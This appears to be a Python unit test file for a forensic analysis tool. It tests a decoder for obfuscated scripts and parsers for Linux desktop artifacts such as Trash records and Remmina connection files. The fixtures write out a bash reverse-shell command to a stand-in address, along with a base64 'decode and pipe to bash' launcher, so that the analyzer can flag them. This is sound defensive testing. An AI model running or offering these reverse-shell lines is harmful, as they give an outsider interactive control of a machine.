#!/usr/bin/env python3
# ==============================================================================
# tests/unit/test_stage7c.py — obfuscation decoder + desktop artifact tests.
# ==============================================================================

from __future__ import annotations

import base64
import sys
import tempfile
import unittest
from pathlib import Path

_HERE = Path(__file__).resolve().parent
_MODULES = _HERE.parent.parent / "modules"
if str(_MODULES) not in sys.path:
    sys.path.insert(0, str(_MODULES))
sys.path.insert(0, str(_MODULES.parent / "modules/core"))
sys.path.insert(0, str(_MODULES.parent / "modules/analyzers"))
sys.path.insert(0, str(_MODULES.parent / "modules/intel"))
sys.path.insert(0, str(_MODULES.parent / "modules/reporting"))

from decode_obfuscated_scripts import decode_b64, decode_hex_escapes, analyze_file  # noqa: E402
from analyze_desktop_artifacts import _trash_info, _remmina  # noqa: E402


class TestObfuscationDecoder(unittest.TestCase):
    def test_base64_decode(self) -> None:
        payload = "/dev/tcp/10.0.0.1/4444"
        enc = base64.b64encode(payload.encode()).decode()
        self.assertEqual(decode_b64(enc), payload)

    def test_hex_escape_decode(self) -> None:
        self.assertEqual(decode_hex_escapes(r"\x2f\x64\x65\x76\x2f\x74\x63\x70"), "/dev/tcp")

    def test_analyze_flags_decoded_reverse_shell(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "evil.sh"
            payload = "bash -i >& /dev/tcp/10.0.0.1/4444"
            enc = base64.b64encode(payload.encode()).decode()
            p.write_text(f"echo {enc} | base64 -d | bash\n")
            hits = analyze_file(p)
            self.assertGreaterEqual(len(hits), 1)
            self.assertIn("obfuscated_suspicious", hits[0]["kind"])
            self.assertIn("decoded", hits[0])  # decoded content is present


class TestDesktopArtifacts(unittest.TestCase):
    def test_trashinfo(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            t = root / "home/u/.local/share/Trash/info/foo.trashinfo"
            t.parent.mkdir(parents=True)
            t.write_text("[Trash Info]\nPath=/home/u/secret.txt\nDeletionDate=2026-12-01T10:00:00\n")
            r = _trash_info(root)
            self.assertEqual(r[0]["deleted_path"], "/home/u/secret.txt")

    def test_remmina_masks_password(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            r = root / "home/u/.local/share/remmina/srv.remmina"
            r.parent.mkdir(parents=True)
            r.write_text("[remmina]\nname=srv\nserver=1.2.3.4\nusername=admin\npassword=secret123\n")
            items = _remmina(root)
            self.assertEqual(items[0]["password"], "****REDACTED****")
            self.assertNotIn("secret123", str(items))


if __name__ == "__main__":
    unittest.main(verbosity=2)
